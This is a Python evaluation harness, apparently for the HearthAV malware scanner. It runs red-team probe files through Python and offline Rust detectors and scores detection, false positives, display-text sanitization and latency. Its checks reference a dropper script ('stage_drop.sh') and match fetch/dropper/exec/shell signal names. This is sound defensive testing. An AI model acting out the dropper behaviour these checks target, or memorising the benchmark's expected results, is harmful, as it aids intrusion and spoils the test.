    corpus_doc = json.loads(corpus_json.read_text(encoding="utf-8"))
    corpus_shas: dict[str, str] = {c["sha256"]: c["id"] for c in corpus_doc["cases"]}

    # 2. Load all 90 H7 Red-Team SHA-256s directly from redteam_wargame_v5.py
    if str(REDTEAM_DIR) not in sys.path:
        sys.path.insert(0, str(REDTEAM_DIR))
    import redteam_wargame_v5

    h7_probes = redteam_wargame_v5.build_redteam_probes()
    h7_shas: dict[str, str] = {p["sha256"]: p["id"] for p in h7_probes}

    assert len(corpus_shas) == 481, f"Expected 481 corpus cases, got {len(corpus_shas)}"
    assert len(h7_shas) == 90, f"Expected 90 H7 probes, got {len(h7_shas)}"
    prior_union = set(corpus_shas) | set(h7_shas)
    assert len(prior_union) == 571, f"Expected 571 unique prior digests, got {len(prior_union)}"

    overlap_corpus: list[dict[str, str]] = []
    overlap_h7: list[dict[str, str]] = []
    seen_gen: dict[str, str] = {}
    internal_dups: list[dict[str, str]] = []
    hygiene_errors: list[str] = []

    for p in probes:
        sha = p["sha256"]
        pid = p["id"]
        if sha in corpus_shas:
            overlap_corpus.append({"gen_id": pid, "corpus_id": corpus_shas[sha], "sha256": sha})
        if sha in h7_shas:
            overlap_h7.append({"gen_id": pid, "h7_id": h7_shas[sha], "sha256": sha})
        if sha in seen_gen:
            internal_dups.append({"first_id": seen_gen[sha], "dup_id": pid, "sha256": sha})
        else:
            seen_gen[sha] = pid
        if p["suite"] != "D":
            hygiene_errors.extend(_check_rfc_hygiene(pid, p["bytes"]))

    total_overlap = len(overlap_corpus) + len(overlap_h7)
    if total_overlap:
        raise AssertionError(
            f"SHA-256 OVERLAP DETECTED: corpus={overlap_corpus}, h7={overlap_h7}"
        )
    if internal_dups:
        raise AssertionError(f"INTERNAL DUPLICATE SHA-256 DETECTED: {internal_dups}")
    if hygiene_errors:
        raise AssertionError(f"RFC 2606 / 5737 HYGIENE VIOLATION: {hygiene_errors}")

    return {
        "corpus_path": str(corpus_json.relative_to(REPO_ROOT)),
        "corpus_sha256": corpus_doc.get("corpus_sha256", ""),
        "corpus_case_count": len(corpus_shas),
        "h7_probe_count": len(h7_shas),
        "total_prior_probes_checked": len(prior_union),
        "gen_probe_count": len(probes),
        "overlap_vs_corpus": len(overlap_corpus),
        "overlap_vs_h7": len(overlap_h7),
        "total_overlap": total_overlap,
        "internal_duplicate_count": len(internal_dups),
        "rfc_hygiene_violations": len(hygiene_errors),
        "disjointness_verified": True,
        "probe_digests": [
            {
                "id": p["id"],
                "suite": p["suite"],
                "rc_class": p["rc_class"],
                "filename": p["filename"],
                "sha256": p["sha256"],
                "byte_len": p["byte_len"],
            }
            for p in probes
        ],
    }


# ---------------------------------------------------------------------------
# Python + `scanner.inspect_static` + Context/Sanitization Evaluator (KVM VM)
# ---------------------------------------------------------------------------
def _setup_hearthav_paths() -> Path:
    src_root = REPO_ROOT / "HearthAV" / "src"
    for sub in sorted(src_root.iterdir()):
        if sub.is_dir() and str(sub) not in sys.path:
            sys.path.insert(0, str(sub))
    return src_root


def _safe_temp_name(filename: str) -> str:
    cleaned = filename.replace("/", "_").replace("\x00", "_")
    return cleaned if cleaned not in ("", ".", "..") else "probe.bin"


def _percentile(vals: list[float], pct: float) -> float:
    if not vals:
        return 0.0
    ordered = sorted(vals)
    idx = max(0, min(len(ordered) - 1, math.ceil((pct / 100.0) * len(ordered)) - 1))
    return round(ordered[idx], 3)


def _eval_suite_c_probe(
    probe: dict[str, Any],
    hp_res: dict[str, Any],
    static_findings: list[tuple[str, str]],
    static_err: str | None,
    *,
    alert_rules_mod: Any,
    audit_records_mod: Any,
    investigation_mod: Any,
    explain_mod: Any,
) -> tuple[bool, list[str], dict[str, Any]]:
    reasons: list[str] = []
    extra_evidence: dict[str, Any] = {}
    if static_err:
        return False, [f"static_exception:{static_err}"], extra_evidence
    if any(lvl == "error" for lvl, _ in static_findings):
        reasons.append(f"static_error:{[r for l, r in static_findings if l == 'error']}")

    chk = probe.get("c_check", "")
    expl = hp_res.get("explanation") or {}
    review_hits = [r for lvl, r in static_findings if lvl == "review"]
    limit_hits = [r for lvl, r in static_findings if lvl == "limit"]
    rev_rule_ids = [alert_rules_mod.classify("review", r)[1] for r in review_hits]
    lim_rule_ids = [alert_rules_mod.classify("limit", r)[1] for r in limit_hits]
    sig_codes = [str(s.get("code", "")) for s in (hp_res.get("signals") or ())]

    if chk == "gen17_sanitization_provenance":
        if not hp_res.get("detected") or not review_hits:
            reasons.append("evaded_detection")

        sig_details = [str(s.get("detail", "")) for s in (hp_res.get("signals") or ())]
        expl_summary = str(expl.get("summary", ""))
        expl_prov = [str(x) for x in (expl.get("provenance") or ())]
        display_strings = sig_details + [expl_summary] + expl_prov

        raw_path = os.fsencode(f"/tmp/gen/{probe['filename']}")
        sample_reasons = review_hits or sig_details[:2]
        audit_strings: list[str] = []
        local_details_subjects: list[str] = []
        for idx_r, r_txt in enumerate(sample_reasons, start=1):
            row = {
                "id": idx_r, "at": 1769904000, "level": "review", "path": raw_path,
                "reason": r_txt, "sha": probe["sha256"], "rule_id": None, "approved": None,
            }
            ent, _, _ = audit_records_mod.entry(row, ({}, {}))
            rec_red = audit_records_mod.record(row, details=False)
            rec_det = audit_records_mod.record(row, details=True)
            lines = investigation_mod._finding_lines(ent, audit_records_mod.advice(ent), False)
            audit_strings.extend([
                json.dumps(ent, ensure_ascii=False),
                json.dumps(rec_red, ensure_ascii=False),
                json.dumps(rec_det, ensure_ascii=False),
                "\n".join(lines),
            ])
            subj = str(rec_det.get("local_details", {}).get("subject", ""))
            local_details_subjects.append(subj)

        all_text = "\n".join(display_strings + audit_strings)

        # 1. Raw ANSI / 8-bit C1 bytes & escape bodies
        if _RAW_ANSI_C1_RE.search(all_text):
            found_ctrl = sorted({f"0x{ord(c):02X}" for c in _RAW_ANSI_C1_RE.findall(all_text)})
            reasons.append(f"raw_ansi_or_c1_bytes_leaked:{found_ctrl}")
        for bad in probe.get("forbidden_substrings", []):
            if bad in "\n".join(display_strings):
                reasons.append(f"leaked_ansi_escape_body:{bad}")

        # 2. Raw invisible / Unicode Tag / Soft Hyphen / BiDi
        if _RAW_BIDI_AND_INVIS_RE.search(all_text):
            found_u = sorted({f"U+{ord(c):04X}" for c in _RAW_BIDI_AND_INVIS_RE.findall(all_text)})
            reasons.append(f"raw_bidi_or_invisible_leaked:{found_u}")

        # 3. Unescaped XML hex entity & bare ampersand for Pango
        for ds in display_strings:
            if _RAW_XML_ENTITY_TAG_RE.search(ds):
                reasons.append(f"unescaped_xml_hex_entity:{ds[:140]!r}")
                break
            if _BARE_UNESCAPED_AMP_RE.search(ds):
                reasons.append(f"unescaped_bare_ampersand:{ds[:140]!r}")
                break

        # 4. Raw Pango tags in signals, explanation, AND audit_records.record(details=True)
        if _RAW_PANGO_RE.search("\n".join(display_strings)):
            reasons.append("raw_pango_in_hp_display")
        if _RAW_PANGO_RE.search("\n".join(audit_strings)):
            reasons.append("raw_pango_in_audit_records_details")

        # 5. Strict idempotence of sanitize_display_text
        idem_samples = [
            probe["hostile_member"],
            probe["filename"],
            expl_summary,
            *sig_details[:3],
        ]
        idem_failures: list[str] = []
        for s in idem_samples:
            once = explain_mod.sanitize_display_text(s)
            twice = explain_mod.sanitize_display_text(once)
            if once != twice:
                idem_failures.append(f"once={once!r} != twice={twice!r}")
        if idem_failures:
            reasons.append(f"sanitize_not_idempotent:{idem_failures[:2]}")

        # 6. Non-truncated provenance containing stage_drop.sh
        prov_joined = " ".join(expl_prov)
        if "stage_drop.sh" not in prov_joined:
            reasons.append(f"provenance_truncated_missing_stage_drop:{expl_prov!r}")

        extra_evidence = {
            "provenance": expl_prov,
            "local_details_subjects": local_details_subjects[:2],
            "idempotence_verified": len(idem_failures) == 0,
            "sanitized_member_preview": explain_mod.sanitize_display_text(probe["hostile_member"]),
        }

    elif chk == "gen18_coverage_targz":
        exp_rule = probe["expected_cov_rule"]
        if hp_res.get("detected") or review_hits:
            reasons.append(f"unexpected_threat_fp:hp={sig_codes},static={rev_rule_ids}")
        if not hp_res.get("limits"):
            reasons.append("hp_incomplete_false_missing_limits")
        if not limit_hits:
            reasons.append("static_no_coverage_limit")
        else:
            if exp_rule not in lim_rule_ids:
                reasons.append(f"expected_{exp_rule}_got:{lim_rule_ids}(hp_limits={hp_res.get('limits')})")
            if lim_rule_ids == ["coverage.probe"] or "coverage.probe" in lim_rule_ids:
                reasons.append(f"collapsed_to_opaque_coverage_probe:{lim_rule_ids}")
        extra_evidence = {"hp_limits": list(hp_res.get("limits") or ()), "static_limit_rules": lim_rule_ids}

    elif chk == "gen19_corroboration_targz":
        if not hp_res.get("detected"):
            reasons.append("hp_evaded")
        if str(hp_res.get("tier", "T0")) != "T4":
            reasons.append(f"hp_expected_T4_got:{hp_res.get('tier')}")
        if "archive.private_stores_v2" not in sig_codes:
            reasons.append(f"hp_missing_archive.private_stores_v2:got={sig_codes}")
        has_dropper_sig = any(
            any(tok in code.lower() for tok in ("fetch", "dropper", "exec", "shell"))
            for code in sig_codes
        )
        if not has_dropper_sig:
            reasons.append(f"hp_short_circuited_missing_dropper:got={sig_codes}")
        distinct_static = sorted(set(rev_rule_ids))
        if len(distinct_static) < 2:
            reasons.append(f"static_short_circuited_rules:{distinct_static}")
        extra_evidence = {"hp_signals": sig_codes, "static_review_rules": distinct_static}

    return len(reasons) == 0, reasons, extra_evidence


def run_python_eval(out_path: Path, corpus_json: Path = DEFAULT_CORPUS_JSON) -> dict[str, Any]:
    _setup_hearthav_paths()
    import alert_rules
    import audit_records
    import hearthprobe
    import hearthprobe_explain
    import investigation
    import scanner

    probes = build_generalization_probes()
    disjoint = verify_disjointness_and_hygiene(probes, corpus_json)

    results: list[dict[str, Any]] = []
    hp_times: list[float] = []
    static_times: list[float] = []
    crashes = 0
    hangs = 0

    with tempfile.TemporaryDirectory(prefix="hearthav-gen-py-") as td:
        tmp_root = Path(td)
        for p in probes:
            pid = p["id"]
            raw = p["bytes"]
            fname = p["filename"]
            mode = p["mode"]

            # 1. Direct HearthProbe-Py scan_bytes
            t0 = time.perf_counter()
            hp_err: str | None = None
            hp_res: dict[str, Any] = {}
            try:
                hp_res = hearthprobe.scan_bytes(Path(fname), raw)
            except Exception as exc:
                hp_err = f"{type(exc).__name__}: {exc}"
                crashes += 1
            hp_ms = round((time.perf_counter() - t0) * 1000.0, 3)
            hp_times.append(hp_ms)

            # 2. Desktop custom static pipeline `scanner.inspect_static` (strictly NO ClamAV)
            cdir = tmp_root / pid
            cdir.mkdir(parents=True, exist_ok=True)
            fpath = cdir / _safe_temp_name(fname)
            fpath.write_bytes(raw)
            os.chmod(fpath, mode & 0o777)
            t1 = time.perf_counter()
            static_err: str | None = None
            static_findings: list[tuple[str, str]] = []
            try:
                with scanner.regular(fpath) as fd:
                    st = os.fstat(fd)
                    static_findings = list(scanner.inspect_static(fpath, fd, st))
            except Exception as exc:
                static_err = f"{type(exc).__name__}: {exc}"
                crashes += 1
            finally:
                try:
                    fpath.unlink(missing_ok=True)
                    cdir.rmdir()
                except OSError:
                    pass
            static_ms = round((time.perf_counter() - t1) * 1000.0, 3)
            static_times.append(static_ms)

            if hp_ms > FUZZ_CEILING_MS or static_ms > FUZZ_CEILING_MS:
                hangs += 1

            hp_detected = bool(hp_res.get("detected")) if not hp_err else False
            hp_tier = str(hp_res.get("tier", "T0"))
            hp_score = float(hp_res.get("score", 0.0))
            hp_signals = [str(s.get("code", "")) for s in (hp_res.get("signals") or ())]
            hp_limits = list(hp_res.get("limits") or ())
            static_reviews = [r for lvl, r in static_findings if lvl == "review"]
            static_limits = [r for lvl, r in static_findings if lvl == "limit"]
            static_errors = [r for lvl, r in static_findings if lvl == "error"]
            static_review_rules = [alert_rules.classify("review", r)[1] for r in static_reviews]
            static_limit_rules = [alert_rules.classify("limit", r)[1] for r in static_limits]
            static_detected = bool(static_reviews)

            suite = p["suite"]
            passed = True
            fail_reasons: list[str] = []
            c_evidence: dict[str, Any] = {}

            if hp_err:
                passed = False
                fail_reasons.append(f"hp_exception:{hp_err}")
            if static_err:
                passed = False
                fail_reasons.append(f"static_exception:{static_err}")
            if static_errors:
                passed = False
                fail_reasons.append(f"static_error:{static_errors}")

            if suite == "A":
                if not hp_detected:
                    passed = False
                    fail_reasons.append(f"hp_evaded(tier={hp_tier},score={hp_score})")
                elif TIER_ORDER.get(hp_tier, 0) < TIER_ORDER.get(p["min_tier"], 1):
                    passed = False
                    fail_reasons.append(f"hp_tier_low({hp_tier}<{p['min_tier']})")
                if not static_detected:
                    passed = False
                    fail_reasons.append("inspect_static_evaded")
            elif suite == "B":
                if hp_detected:
                    passed = False
                    fail_reasons.append(f"hp_fp(tier={hp_tier},sigs={hp_signals})")
                if static_detected:
                    passed = False
                    fail_reasons.append(f"inspect_static_fp(rules={static_review_rules})")
                if static_limits:
                    passed = False
                    fail_reasons.append(f"spurious_limit({static_limit_rules})")
            elif suite == "C":
                c_ok, c_reasons, c_evidence = _eval_suite_c_probe(
                    p, hp_res, static_findings, static_err,
                    alert_rules_mod=alert_rules,
                    audit_records_mod=audit_records,
                    investigation_mod=investigation,
                    explain_mod=hearthprobe_explain,
                )
                if not c_ok:
                    passed = False
                    fail_reasons.extend(c_reasons)
            elif suite == "D":
                if hp_ms > FUZZ_CEILING_MS:
                    passed = False
                    fail_reasons.append(f"hp_latency_sla_exceeded:{hp_ms}ms>{FUZZ_CEILING_MS}ms")
                if static_ms > FUZZ_CEILING_MS:
                    passed = False
                    fail_reasons.append(f"static_latency_sla_exceeded:{static_ms}ms>{FUZZ_CEILING_MS}ms")

            results.append({
                "id": pid,
                "suite": suite,
                "rc_class": p["rc_class"],
                "category": p["category"],
                "title": p["title"],
                "filename": fname,
                "sha256": p["sha256"],
                "byte_len": p["byte_len"],
                "min_tier": p["min_tier"],
                "root_cause_target": p["root_cause_target"],
                "expected_detected": p["expected_detected"],
                "passed_py": passed,
                "fail_reasons_py": fail_reasons,
                "c_evidence": c_evidence,
                "py_hp": {
                    "detected": hp_detected,
                    "tier": hp_tier,
                    "score": hp_score,
                    "signals": hp_signals,
                    "limits": hp_limits,
                    "incomplete": bool(hp_limits),
                    "elapsed_ms": hp_ms,
                    "error": hp_err,
                    "explanation_summary": str((hp_res.get("explanation") or {}).get("summary", ""))[:240],
                    "explanation_provenance": list((hp_res.get("explanation") or {}).get("provenance") or ()),
                },
                "py_static": {
                    "detected": static_detected,
                    "review_rules": static_review_rules,
                    "limit_rules": static_limit_rules,
                    "errors": static_errors,
                    "elapsed_ms": static_ms,
                    "error": static_err,
                },
            })

    doc = {
        "schema": "hearthav.scanner.v5.redteam_gen_py.v1",
        "environment": {
            "platform": platform.platform(),
            "kernel": platform.release(),
            "python": platform.python_version(),
        },
        "disjointness_proof": disjoint,
        "summary_py": {
            "total_probes": len(results),
            "crashes": crashes,
            "hangs_over_250ms": hangs,
            "hp_p50_ms": _percentile(hp_times, 50),
            "hp_p99_ms": _percentile(hp_times, 99),
            "hp_max_ms": round(max(hp_times), 3) if hp_times else 0.0,
            "static_p50_ms": _percentile(static_times, 50),
            "static_p99_ms": _percentile(static_times, 99),
            "static_max_ms": round(max(static_times), 3) if static_times else 0.0,
        },
        "results": results,
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(doc, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
    return doc


# ---------------------------------------------------------------------------
# Offline Docker Rust `hearth-probe` Detailed Evaluator (ALL 20 Probes!)
# ---------------------------------------------------------------------------
_RUST_DETAILED_EVAL_MAIN = r'''
use std::fs;
use std::io::{self, BufRead, BufReader, Write};
use std::panic::{catch_unwind, AssertUnwindSafe};
use std::time::Instant;

use hearth_probe::ProbeEngine;

fn esc_json(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('"');
    for ch in s.chars() {
        match ch {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => out.push_str(&format!("\\u{:04x}", c as u32)),
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

fn main() {
    let manifest_path = std::env::args().nth(1).expect("manifest path");
    let engine = ProbeEngine::new();
    let f = fs::File::open(&manifest_path).expect("open manifest");
    let mut stdout = io::BufWriter::new(io::stdout());
    for line in BufReader::new(f).lines() {
        let line = line.expect("read line");
        if line.trim().is_empty() {
            continue;
        }
        let mut parts = line.splitn(3, '\t');
        let pid = parts.next().unwrap_or("");
        let path = parts.next().unwrap_or("");
        let hint = parts.next().unwrap_or("");
        let data = match fs::read(path) {
            Ok(b) => b,
            Err(e) => {
                writeln!(
                    stdout,
                    "{{\"id\":{},\"error\":{}}}",
                    esc_json(pid),
                    esc_json(&format!("io_error: {e}"))
                ).unwrap();
                continue;
            }
        };
        let t0 = Instant::now();
        let res = catch_unwind(AssertUnwindSafe(|| engine.scan_bytes_detailed(hint, &data)));
        let ms = (t0.elapsed().as_secs_f64() * 1000.0 * 1000.0).round() / 1000.0;
        match res {
            Ok(det) => {
                let v = det.verdict;
                let sigs: Vec<String> = det.signals.iter().map(|s| esc_json(&s.code)).collect();
                let gaps: Vec<String> = v.coverage_gaps.iter().map(|g| esc_json(g)).collect();
                let score = (f64::from(v.score) * 10000.0).round() / 10000.0;
                writeln!(
                    stdout,
                    "{{\"id\":{},\"detected\":{},\"tier\":{},\"score\":{},\"top_signal\":{},\"signals\":[{}],\"incomplete\":{},\"coverage_gaps\":[{}],\"elapsed_ms\":{},\"error\":null}}",
                    esc_json(pid),
                    v.detected,
                    v.tier,
                    score,
                    esc_json(&v.top_signal),
                    sigs.join(","),
                    v.incomplete,
                    gaps.join(","),
                    ms,
                ).unwrap();
            }
            Err(_) => {
                writeln!(
                    stdout,
                    "{{\"id\":{},\"detected\":false,\"tier\":0,\"score\":0.0,\"top_signal\":\"\",\"signals\":[],\"incomplete\":false,\"coverage_gaps\":[],\"elapsed_ms\":{},\"error\":\"rust_panic\"}}",
                    esc_json(pid),
                    ms,
                ).unwrap();
            }
        }
    }
    stdout.flush().unwrap();
}
'''


def run_rust_eval(
    out_path: Path,
    *,
    image: str = DEFAULT_RUST_IMAGE,
    corpus_json: Path = DEFAULT_CORPUS_JSON,
) -> dict[str, Any]:
    t0 = time.perf_counter()
    probes = build_generalization_probes()
    disjoint = verify_disjointness_and_hygiene(probes, corpus_json)

    core_dir = (REPO_ROOT / "HearthAV" / "core").resolve()
    cargo_home = (Path.home() / ".cargo").resolve()
    if not core_dir.is_dir():
        raise FileNotFoundError(f"Rust workspace not found: {core_dir}")
    if not cargo_home.is_dir():
        raise FileNotFoundError(f"Offline Cargo cache not found: {cargo_home}")

    with tempfile.TemporaryDirectory(prefix="hearthav-gen-rs-") as td:
        work = Path(td)
        files_dir = work / "files"
        files_dir.mkdir(parents=True, exist_ok=True)
        eval_crate = work / "eval_crate"
        (eval_crate / "src").mkdir(parents=True, exist_ok=True)
        (eval_crate / "Cargo.toml").write_text(
            '[package]\nname = "gen_eval"\nversion = "0.1.0"\nedition = "2021"\n\n'
            '[dependencies]\nhearth-probe = { path = "/work/core/crates/hearth-probe" }\n',
            encoding="utf-8",
        )
        (eval_crate / "src" / "main.rs").write_text(_RUST_DETAILED_EVAL_MAIN, encoding="utf-8")

        manifest_path = work / "manifest.tsv"
        out_jsonl = work / "rust_out.jsonl"

        manifest_lines: list[str] = []
        for p in probes:
            pid = p["id"]
            cdir = files_dir / pid
            cdir.mkdir(parents=True, exist_ok=True)
            fname = _safe_temp_name(p["filename"])
            fpath = cdir / fname
            fpath.write_bytes(p["bytes"])
            guest_path = f"/work/input/files/{pid}/{fname}"
            hint = p["filename"].replace("\t", " ").replace("\n", " ").replace("\r", " ")
            manifest_lines.append(f"{pid}\t{guest_path}\t{hint}")

        manifest_path.write_text("\n".join(manifest_lines) + "\n", encoding="utf-8")

        bash_cmd = (
            "set -euo pipefail; "
            "export CARGO_TARGET_DIR=/tmp/hearth-gen-target; "
            "export CARGO_HOME=/opt/cargo_cache; "
            "cp /work/core/Cargo.lock /work/input/eval_crate/Cargo.lock; "
            "cd /work/input/eval_crate; "
            "cargo build --release --offline >&2; "
            "/tmp/hearth-gen-target/release/gen_eval /work/input/manifest.tsv > /work/input/rust_out.jsonl"
        )
        uid_gid = f"{os.getuid()}:{os.getgid()}"
        cmd = [
            "docker", "run", "--rm",
            "--network", "none",
            "-u", uid_gid,
            "-v", f"{core_dir}:/work/core:ro",
            "-v", f"{cargo_home}:/opt/cargo_cache:ro",
            "-v", f"{work}:/work/input:rw",
            image,
            "bash", "-c", bash_cmd,
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, check=False)
        if proc.returncode != 0:
            raise RuntimeError(
                f"Offline Rust gen_eval failed (rc={proc.returncode}):\n"
                f"STDERR:\n{proc.stderr[-3000:]}\nSTDOUT:\n{proc.stdout[-1000:]}"
            )

        results_by_id: dict[str, dict[str, Any]] = {}
        rust_panics = 0
        for line in out_jsonl.read_text(encoding="utf-8").splitlines():
            line = line.strip()
            if not line:
                continue
            row = json.loads(line)
            pid = row.get("id")
            if not pid:
                continue
            if row.get("error"):
                rust_panics += 1
            results_by_id[pid] = {
                "detected": bool(row.get("detected")),
                "tier": f"T{int(row.get('tier', 0))}",
                "score": float(row.get("score", 0.0)),
                "top_signal": str(row.get("top_signal", "")),
                "signals": list(row.get("signals") or ()),
                "incomplete": bool(row.get("incomplete")),
                "coverage_gaps": list(row.get("coverage_gaps") or ()),
                "elapsed_ms": round(float(row.get("elapsed_ms", 0.0)), 3),
                "error": row.get("error"),
            }

    doc = {
        "schema": "hearthav.scanner.v5.redteam_gen_rust.v1",
        "image": image,
        "uid_gid": f"{os.getuid()}:{os.getgid()}",
        "network": "none",
        "disjointness_verified": disjoint["disjointness_verified"],
        "probes_expected": len(probes),
        "probes_evaluated": len(results_by_id),
        "rust_panics": rust_panics,
        "elapsed_s": round(time.perf_counter() - t0, 3),
        "results_by_id": results_by_id,
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(doc, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
    return doc


# ---------------------------------------------------------------------------
# Merge Python VM + Rust Docker Reports & Evaluate Strict Law 5 Gates
# ---------------------------------------------------------------------------
def merge_reports(
    py_json: Path,
    rs_json: Path,
    out_path: Path,
    *,
    h7_post_blue_json: Path = DEFAULT_H7_POST_BLUE_JSON,
) -> dict[str, Any]:
    py_doc = json.loads(py_json.read_text(encoding="utf-8"))
    rs_doc = json.loads(rs_json.read_text(encoding="utf-8"))
    rs_map: dict[str, dict[str, Any]] = rs_doc["results_by_id"]

    # Verify H7 90-probe post-Blue verification JSON
    h7_post_summary: dict[str, Any] = {"present": False, "all_100_pct": False}
    if h7_post_blue_json.is_file():
        h7_doc = json.loads(h7_post_blue_json.read_text(encoding="utf-8"))
        m7 = h7_doc.get("metrics", {})
        h7_ok = (
            h7_doc.get("verdict") == "ACCEPT"
            and m7.get("suite_a_evasions", {}).get("recall_unified_pct") == 100.0
            and m7.get("suite_a_evasions", {}).get("recall_rust_hp_pct") == 100.0
            and m7.get("suite_b_benign_twins", {}).get("fpr_unified_pct") == 0.0
            and m7.get("suite_b_benign_twins", {}).get("fpr_rust_hp_pct") == 0.0
            and m7.get("suite_c_context_sanitization", {}).get("score_pct") == 100.0
            and m7.get("suite_d_fuzz_latency", {}).get("score_pct") == 100.0
            and m7.get("suite_e_py_rust_parity", {}).get("parity_pct") == 100.0
        )
        h7_post_summary = {
            "present": True,
            "path": str(h7_post_blue_json.relative_to(REPO_ROOT)),
            "verdict": h7_doc.get("verdict"),
            "all_100_pct": h7_ok,
            "suite_a_recall_pct": m7.get("suite_a_evasions", {}).get("recall_unified_pct"),
            "suite_b_fpr_pct": m7.get("suite_b_benign_twins", {}).get("fpr_unified_pct"),
            "suite_c_context_pct": m7.get("suite_c_context_sanitization", {}).get("score_pct"),
            "suite_d_fuzz_pct": m7.get("suite_d_fuzz_latency", {}).get("score_pct"),
            "suite_e_parity_pct": m7.get("suite_e_py_rust_parity", {}).get("parity_pct"),
        }

    merged_rows: list[dict[str, Any]] = []
    parity_diffs: list[dict[str, Any]] = []

    rs_times: list[float] = []
    rs_hangs = 0
    parity_total = 0
    parity_matches = 0
    det_parity_matches = 0

    for row in py_doc["results"]:
        pid = row["id"]
        rs = rs_map.get(pid)
        row["rust_hp"] = rs
        rs_fail_reasons: list[str] = []

        if rs is not None:
            rs_times.append(float(rs["elapsed_ms"]))
            if float(rs["elapsed_ms"]) > FUZZ_CEILING_MS:
                rs_hangs += 1
                rs_fail_reasons.append(f"rs_latency_sla_exceeded:{rs['elapsed_ms']}ms>{FUZZ_CEILING_MS}ms")
            if rs.get("error"):
                rs_fail_reasons.append(f"rs_error:{rs['error']}")

            py_det = bool(row["py_hp"]["detected"])
            rs_det = bool(rs["detected"])
            py_inc = bool(row["py_hp"]["incomplete"])
            rs_inc = bool(rs["incomplete"])
            det_match = py_det == rs_det
            inc_match = py_inc == rs_inc

            # Check Rust-specific expectations per suite/probe
            suite = row["suite"]
            if suite == "A":
                if not rs_det:
                    rs_fail_reasons.append(f"rs_evaded(tier={rs['tier']},score={rs['score']})")
                elif TIER_ORDER.get(rs["tier"], 0) < TIER_ORDER.get(row.get("min_tier", "T2"), 2):
                    rs_fail_reasons.append(f"rs_tier_low({rs['tier']}<{row.get('min_tier', 'T2')})")
            elif suite == "B":
                if rs_det:
                    rs_fail_reasons.append(f"rs_fp(tier={rs['tier']},sigs={rs['signals']})")
            elif suite == "C":
                if pid == "GEN_17" and not rs_det:
                    rs_fail_reasons.append("rs_evaded_gen17")
                elif pid == "GEN_18":
                    if rs_det:
                        rs_fail_reasons.append(f"rs_fp_gen18:{rs['signals']}")
                    if not rs_inc:
                        rs_fail_reasons.append("rs_missing_incomplete_gen18")
                elif pid == "GEN_19":
                    rs_sigs = list(rs.get("signals") or ())
                    if not rs_det or rs["tier"] != "T4":
                        rs_fail_reasons.append(f"rs_expected_T4_got:{rs['tier']}")
                    if "archive.private_stores_v2" not in rs_sigs:
                        rs_fail_reasons.append(f"rs_missing_archive.private_stores_v2:got={rs_sigs}")
                    if not any(
                        any(tok in s.lower() for tok in ("fetch", "dropper", "exec", "shell"))
                        for s in rs_sigs
                    ):
                        rs_fail_reasons.append(f"rs_short_circuited_missing_dropper:got={rs_sigs}")

            # Parity check: detected (+ incomplete on GEN_18, + T4/private_stores_v2 on GEN_19)
            if pid == "GEN_18":
                full_match = det_match and inc_match
            elif pid == "GEN_19":
                py_has_v2 = "archive.private_stores_v2" in row["py_hp"]["signals"]
                rs_has_v2 = "archive.private_stores_v2" in (rs.get("signals") or ())
                full_match = det_match and (py_has_v2 == rs_has_v2) and (row["py_hp"]["tier"] == rs["tier"])
            else:
                full_match = det_match

            parity_total += 1
            if det_match:
                det_parity_matches += 1
            if full_match:
                parity_matches += 1
            else:
                parity_diffs.append({
                    "id": pid,
                    "suite": row["suite"],
                    "rc_class": row["rc_class"],
                    "title": row["title"],
                    "py_detected": py_det,
                    "rs_detected": rs_det,
                    "py_tier": row["py_hp"]["tier"],
                    "rs_tier": rs["tier"],
                    "py_signals": row["py_hp"]["signals"],
                    "rs_signals": rs.get("signals", []),
                    "py_incomplete": py_inc,
                    "rs_incomplete": rs_inc,
                    "py_limits": row["py_hp"]["limits"],
                    "rs_gaps": rs["coverage_gaps"],
                })
            row["parity_detected_match"] = det_match
            row["parity_incomplete_match"] = inc_match
            row["parity_full_match"] = full_match
        else:
            rs_fail_reasons.append("rs_missing_result")

        row["fail_reasons_rs"] = rs_fail_reasons
        row["passed_unified"] = bool(row["passed_py"]) and len(rs_fail_reasons) == 0
        merged_rows.append(row)

    suite_a = [r for r in merged_rows if r["suite"] == "A"]
    suite_b = [r for r in merged_rows if r["suite"] == "B"]
    suite_c = [r for r in merged_rows if r["suite"] == "C"]
    suite_d = [r for r in merged_rows if r["suite"] == "D"]

    a_py_hp_hit = sum(1 for r in suite_a if r["py_hp"]["detected"] and TIER_ORDER.get(r["py_hp"]["tier"], 0) >= TIER_ORDER.get(r["min_tier"], 2))
    a_py_static_hit = sum(1 for r in suite_a if r["py_static"]["detected"])
    a_py_pass = sum(1 for r in suite_a if r["passed_py"])
    a_rs_hit = sum(
        1 for r in suite_a
        if (r["rust_hp"] or {}).get("detected")
        and TIER_ORDER.get((r["rust_hp"] or {}).get("tier", "T0"), 0) >= TIER_ORDER.get(r["min_tier"], 2)
    )
    a_unified_pass = sum(1 for r in suite_a if r["passed_unified"])

    b_py_hp_fp = sum(1 for r in suite_b if r["py_hp"]["detected"])
    b_py_static_fp = sum(1 for r in suite_b if r["py_static"]["detected"])
    b_py_any_fp = sum(1 for r in suite_b if not r["passed_py"])
    b_rs_fp = sum(1 for r in suite_b if (r["rust_hp"] or {}).get("detected"))
    b_unified_fp = sum(1 for r in suite_b if not r["passed_unified"])

    c_py_pass = sum(1 for r in suite_c if r["passed_py"])
    c_unified_pass = sum(1 for r in suite_c if r["passed_unified"])
    d_unified_pass = sum(1 for r in suite_d if r["passed_unified"])

    recall_unified_pct = round(100.0 * a_unified_pass / max(1, len(suite_a)), 2)
    recall_py_pct = round(100.0 * a_py_pass / max(1, len(suite_a)), 2)
    recall_py_hp_pct = round(100.0 * a_py_hp_hit / max(1, len(suite_a)), 2)
    recall_py_static_pct = round(100.0 * a_py_static_hit / max(1, len(suite_a)), 2)
    recall_rs_pct = round(100.0 * a_rs_hit / max(1, len(suite_a)), 2)

    fpr_unified_pct = round(100.0 * b_unified_fp / max(1, len(suite_b)), 2)
